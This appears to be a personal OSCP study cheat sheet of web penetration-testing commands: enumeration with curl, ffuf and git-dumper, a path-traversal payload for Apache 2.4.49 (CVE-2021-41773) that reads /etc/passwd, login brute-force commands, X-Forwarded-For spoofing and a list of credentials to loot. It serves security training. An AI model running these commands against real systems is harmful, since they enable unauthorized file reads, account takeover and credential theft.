# OSCP Cheat Sheet

Commands and methodology notes, organized by attack phase.
Variables used in the examples:

```bash
export IP=10.10.10.10        # target
export URL=http://$IP        # web base URL
export LHOST=10.10.14.5      # my Kali
```

## Contents

1. [Methodology](#1-methodology)
2. [Toolbox](#2-toolbox)
   - 2.1 [Raw HTTP with curl](#21-raw-http-with-curl)
   - 2.2 [Burp Suite](#22-burp-suite)
   - 2.3 [Wordlists](#23-wordlists)
3. [Enumeration](#3-enumeration)
   - 3.1 [Web](#31-web)
     - 3.1.1 [Fingerprinting](#311-fingerprinting)
     - 3.1.2 [SPA vs MPA](#312-spa-vs-mpa)
     - 3.1.3 [Paths and files](#313-paths-and-files)
     - 3.1.4 [Source code leaks: exposed .git](#314-source-code-leaks-exposed-git)
     - 3.1.5 [Virtual hosts](#315-virtual-hosts)
     - 3.1.6 [IDs and hidden parameters](#316-ids-and-hidden-parameters)
4. [Exploitation](#4-exploitation)
   - 4.1 [Public exploits for known versions](#41-public-exploits-for-known-versions)
   - 4.2 [Path traversal](#42-path-traversal)
   - 4.3 [Login brute force](#43-login-brute-force)
   - 4.4 [Bypassing IP-based restrictions](#44-bypassing-ip-based-restrictions)
5. [Loot and credentials](#5-loot-and-credentials)
6. [Gotchas that already got me](#6-gotchas-that-already-got-me)
   - 6.1 [HTTP and curl](#61-http-and-curl)
   - 6.2 [Fuzzing](#62-fuzzing)
   - 6.3 [Exploits and loot](#63-exploits-and-loot)

---

## 1. Methodology

1. **Recon first, exploit later.** Write down everything you see (headers, paths, versions).
2. Browse the site like a normal user with Burp capturing.
3. Identify the tech stack (backend, framework, frontend) → look up CVEs for that version.
4. SPA? Read the JS: endpoints, API routes, secrets.
5. Fuzzing: paths → extensions/backups → vhosts → parameters.
6. Every new finding (path, vhost, credential) = **enumerate again** from there.

---

## 2. Toolbox

### 2.1 Raw HTTP with curl

```bash
curl -i $URL                          # headers + body
curl -I $URL                          # headers only (HEAD)
curl -v $URL                          # full exchange (request and response)
curl -X OPTIONS -i $URL/path          # which verbs it accepts (check the Allow header)
curl -X POST -d 'user=a&pass=b' $URL/login
curl -X POST -H 'Content-Type: application/json' -d '{"user":"a"}' $URL/api/login
curl -b 'session=abc123' $URL/panel   # send a cookie
curl -c cookies.txt -b cookies.txt ...  # save and reuse cookies
curl -H 'Host: admin.target.local' $URL  # switch vhost
curl -L $URL                          # follow redirects
curl -k https://$IP                   # ignore the certificate
curl -x http://127.0.0.1:8080 $URL    # go through Burp
curl --path-as-is $URL/a/../b         # send ../ as-is (curl normally "cleans" it)
```

URL anatomy: `/path?param1=a&param2=b` — before `?` = path, after = parameters, `&` joins them.
GET puts params in the URL; POST puts them in the body (`-d`), labelled by `Content-Type`.

Status codes that matter:

| Code | What it means for me |
|---|---|
| 200 | It exists and I can see it |
| 301/302 | Redirect: check where it goes (`Location`) |
| 400 | Bad request: the server read my input and didn't like it (often = known param, bad value) |
| 401 | Asks for authentication |
| 403 | **Exists** but I'm not allowed → note it and come back |
| 404 | Doesn't exist (or pretends not to: compare sizes) |
| 405 | The resource exists, the **verb** doesn't → try others (`Allow`) |
| 500 | I broke it: read the error, it often leaks tech/paths |

Cookie flags: `HttpOnly` (JS can't read it → XSS can't steal it), `Secure` (HTTPS only), `SameSite` (CSRF).

### 2.2 Burp Suite

| Tool | What for |
|---|---|
| Proxy → HTTP history | See everything the site does |
| Repeater (`Ctrl+R`) | Edit and resend a request by hand |
| Intruder (`Ctrl+I`) | Fuzzing/brute force on a `§x§` position |
| Decoder | Base64, URL, hex... |
| Comparer | Diff two responses |

Burp listens on 8080: run local test apps on another port.

### 2.3 Wordlists

| Use | Path on Kali |
|---|---|
| Paths (fast) | `/usr/share/wordlists/dirb/common.txt` |
| Paths (big) | `/usr/share/wordlists/dirb/big.txt` |
| Paths (medium) | `/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt` |
| Paths (Spanish) | `/usr/share/wordlists/dirb/spanish.txt` |
| Files | `/usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt` |
| Subdomains/vhosts | `/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt` |
| Parameters | `/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt` |
| Usernames | `/usr/share/seclists/Usernames/top-usernames-shortlist.txt` |
| Passwords | `/usr/share/wordlists/rockyou.txt` |

---

## 3. Enumeration

### 3.1 Web

#### 3.1.1 Fingerprinting

```bash
curl -I $URL                    # Server, X-Powered-By, Set-Cookie
whatweb $URL
nikto -h $URL
nuclei -u $URL
```

| Clue | Likely backend |
|---|---|
| `PHPSESSID`, `.php` | PHP |
| `ASP.NET_SessionId`, `.aspx`, `X-AspNet-Version`, `__VIEWSTATE` | ASP.NET |
| `JSESSIONID`, `.jsp`, `.do`, Tomcat error page | Java |
| `X-Powered-By: Express`, `connect.sid` | Node.js |
| `csrftoken` + `sessionid`, yellow debug page | Python (Django) |
| `_session_id`, `.erb` | Ruby (Rails) |

Trick: trigger an **error** (weird path, wrongly typed parameter) — the error page gives away the framework.
An exact version in `Server` → go to [4.1](#41-public-exploits-for-known-versions).

Always read the page source (`Ctrl+U`): developer comments leak params, paths, credentials.

#### 3.1.2 SPA vs MPA

- **MPA**: the server sends ready-made HTML. `Ctrl+U` = what you see.
- **SPA**: you get an almost empty HTML + a JS bundle that pulls data from an API. `Ctrl+U` ≠ DOM (Elements).
- In an SPA **the JS is the treasure map**: search Sources for `/api/`, `fetch(`, `axios`, `token`, `key`, `admin`.
- Where to fuzz: in an SPA almost any path returns the same `index.html` (200) → fuzz the **API**, not the frontend routes.

#### 3.1.3 Paths and files

```bash
# paths
ffuf -u $URL/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
gobuster dir -u $URL -w /usr/share/wordlists/dirb/common.txt

# files with extensions
ffuf -u $URL/FUZZ -w raft-medium-files.txt -e .php,.txt,.bak,.old,.zip
gobuster dir -u $URL -w common.txt -x php,txt,bak

# recursive
ffuf -u $URL/FUZZ -w list.txt -recursion -recursion-depth 2
```

Filtering noise (when everything returns 200 or the 404 is fake):

```bash
-mc 200,301,302,403      # show only these codes
-mc all                  # show every code (default matcher hides 400, 404, 429...)
-fc 404                  # hide a code
-fs 1234                 # hide by size (the "fake 404" size)
-fw 12 / -fl 5           # hide by word / line count
```

Several filters = hidden if it matches **any** of them.

**Backups** — always try them on files you found (`index.php`, `config.php`...):
`.bak` `.old` `.orig` `.save` `.swp` `~` `.zip` `.tar.gz` `.sql` `.txt` `.copy`

```bash
ffuf -u $URL/config.phpFUZZ -w <(printf '%s\n' .bak .old .orig .save .swp '~' .txt)
```

Files I always check: `robots.txt`, `sitemap.xml`, `.git/`, `.env`, `backup/`, `/admin`.

#### 3.1.4 Source code leaks: exposed .git

Confirm with a file every repo has, then dump the whole history:

```bash
curl -i $URL/.git/HEAD                 # 200 + "ref: refs/heads/..." = exposed (works even with listing off)
pipx install git-dumper                # not in Kali apt
git-dumper $URL/.git/ ./repo && cd repo
git log --oneline --all                # --all: other branches hide secrets too
git branch -a
git show <hash>                        # red "-" = removed, green "+" = added
git log -p --all | grep -iE 'pass|key|token|secret'
```

Read commit messages like a detective: "fix: move credentials…" points at the commit *before* it. Deleted ≠ gone.
Big repos: `gitleaks` / `trufflehog` scan for secrets automatically.

#### 3.1.5 Virtual hosts

One server (same IP) serves different sites depending on the `Host` header.

```bash
ffuf -u $URL -H 'Host: FUZZ.target.local' \
     -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <default_size>
gobuster vhost -u http://target.local -w subdomains.txt --append-domain

echo "$IP admin.target.local" | sudo tee -a /etc/hosts   # only to browse what you found
```

First check the size of the "default" response (a made-up vhost) and filter it with `-fs`.
Every vhost found → add it to `/etc/hosts` and **enumerate from scratch** (`dev`/`staging` are the least protected).

#### 3.1.6 IDs and hidden parameters

```bash
# IDs: copy the real FORMAT (leading zeros)
seq -w 0001 0500 > ids.txt
ffuf -u $URL/invoice?id=FUZZ -w ids.txt -fc 404

# hidden parameters (GET) — keep the real params, -mc all so 400s aren't hidden
ffuf -u "$URL/page?id=1&FUZZ=1" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -mc all -fs <size>
# repeat with another value (test, true): some params only react to one type
arjun -u "$URL/page?id=1"     # same idea, automated

# hidden parameters in the body: form, then JSON (ffuf does NOT set Content-Type for you)
ffuf -u $URL/api -X POST -d 'FUZZ=test' -H 'Content-Type: application/x-www-form-urlencoded' -w burp-parameter-names.txt -fs <size>
ffuf -u $URL/api -X POST -d '{"FUZZ":"test"}' -H 'Content-Type: application/json' -w burp-parameter-names.txt -fs <size>
```

Two steps: **1) the name** (any value; you only want the response to *change*, an error counts) → **2) the value**:
read the error first, then guess from the name (`debug`/`is_*` → boolean, `file`/`path` → LFI, `url`/`next` → SSRF/redirect, `cmd` → command injection), then fuzz a short list:

```bash
printf '%s\n' true false 1 0 yes no on off admin test ../../etc/passwd > values.txt
ffuf -u "$URL/page?id=1&param=FUZZ" -w values.txt -mc all
```

---

## 4. Exploitation

### 4.1 Public exploits for known versions

Version (from `Server`, `X-Powered-By`, error pages, footers) → search → **read** → adapt → run.

```bash
searchsploit apache 2.4.49        # offline copy of Exploit-DB
searchsploit -p 50383             # show full path (check it's the right one!)
searchsploit -m 50383             # copy it here, then READ it
```

- Never run an exploit you haven't read (random GitHub PoCs can be fake or malware).
- Public exploits hardcode defaults (paths, ports, users). If it fails, split it into pieces and test each one: does the entry path even exist? → fuzz for the real one and swap it in.

### 4.2 Path traversal

`../` = "go up one folder"; enough of them walk out of the web root to any file.
Filters that block `..` can often be beaten by encoding it (`%2e` = `.`, `%2f` = `/`).

Example — Apache 2.4.49 (CVE-2021-41773): `.%2e` passes the filter (checked before decoding). Needs an existing, accessible alias/dir as entry point (default `/cgi-bin/`):

```bash
curl -s --path-as-is "$URL/<dir>/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
```

### 4.3 Login brute force

```bash
# password only
ffuf -u $URL/login -X POST -d 'user=admin&pass=FUZZ' \
     -H 'Content-Type: application/x-www-form-urlencoded' -w pass.txt -fc 401

# user AND password (generic "invalid credentials" = no user enumeration)
ffuf -u $URL/login -X POST -d 'user=USER&pass=PASS' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt:USER \
     -w <(head -500 /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt):PASS \
     -mode clusterbomb -fc 401
```

Requests = users × passwords: start short (lockouts, noise). Try creds found elsewhere and defaults first.

### 4.4 Bypassing IP-based restrictions

**403 "internal network only"** → spoof the source IP on every request:
`-H 'X-Forwarded-For: 127.0.0.1'` (also try `10.x`, `172.16-31.x`, `192.168.x`; headers `X-Real-IP`, `X-Originating-IP`, `X-Client-IP`).

---

## 5. Loot and credentials

What to note from any file, repo or dump:

- **Passwords** → try them everywhere (password reuse: SSH, panels, other users).
- **Password patterns** (`Env-Service-Year!`) → build a short candidate list.
- **API keys / tokens** (`sk_live_` = production) → critical finding.
- **Internal IPs and hostnames** → new targets (vhosts, pivoting).
- **Usernames and email format** (commit authors, `jsmith@` → first initial + surname) → guess other users.
- **`/etc/passwd`**: users with a real shell (`/bin/bash`, `/bin/sh`) = real accounts to target. Read comments too.
- **`.env` files**: where apps keep their secrets — check `/.env` and every repo.

---

## 6. Gotchas that already got me

### 6.1 HTTP and curl

- **405 ≠ doesn't exist.** The resource is there; change the verb and check `Allow`.
- **400 ≠ 401.** 400 = "I don't understand your input"; 401 = "log in first".
- **`Host` vs `X-Forwarded-For`.** `Host` picks *which site* you get (vhost); `X-Forwarded-For` says *who you are* (source IP, to get past IP-based filters).
- **`/etc/hosts` vs `Host`.** `/etc/hosts` tells MY box where a name lives; `Host` tells the SERVER which site. Vhost fuzzing needs only the header; add each vhost found to `/etc/hosts` to browse it.
- **Headers are `Name: value`.** `-H 'application/json'` sends nothing useful; it's `-H 'Content-Type: application/json'`.
- **JSON bodies:** `{"key": "value"}` — quoted keys, `:` not `=`, numbers with leading zeros go as strings (`"00042"`).
- **Quoting JSON in bash:** one pair of single quotes around it: `-d '{"a":"b"}'`. `''{...}''` strips the inner quotes.
- **APIs talk.** Read each error (405 → `Allow`, 415 → Content-Type, 422 → missing field) and fix one thing at a time.

### 6.2 Fuzzing

- **ID format.** If IDs look like `0042`, fuzzing `42` finds nothing → `seq -w`.
- **IDs: fuzz the whole space.** 5 digits = `seq -w 00000 99999`. Pinning a prefix (`00FUZZ`) tests 1% of it.
- **Backups.** Always try backup extensions on the files I already know.
- **Files vs backups are two steps.** First `/FUZZ` + files list + `-e .php` (what exists?), then `/known.phpFUZZ` + a short suffix list (does it have a copy?). Don't mix them.
- **Soft 404 that echoes the path.** Size changes with every request, so `-fs` fails → filter by words (`-fw`) or regex (`-fr`).
- **Never `-fc 200`** to kill a soft 404: it also hides every real page. Filter what makes the noise different, not the "good" code.
- **ffuf hides 400 by default.** A known param with a bad value often answers 400 → when hunting params use `-mc all`.
- **Path vs parameter.** `/api/FUZZ` = which pages exist; `/api?FUZZ=x` = which params a known page understands. Params can also live in the body (form/JSON): test all three.
- **Directories list ≠ files list.** `raft-*-directories` won't find `config.php`.
- **Wordlist language.** Default pages (Apache "It works!") are always English; dirs are named by whoever built the site → try `spanish.txt` etc.

### 6.3 Exploits and loot

- **Check you're reading the right exploit.** One wrong digit in the EDB id = a different exploit; use `searchsploit -p`.
- **Exploit returns 404?** Test the entry path alone before blaming the target file.
- **`git log` shows only the current branch.** Always `--all`.
- **A secret "fixed" in history may still be live elsewhere.** Check the *current* version of every file too.
- **Recon against real targets**: check the program's scope first.
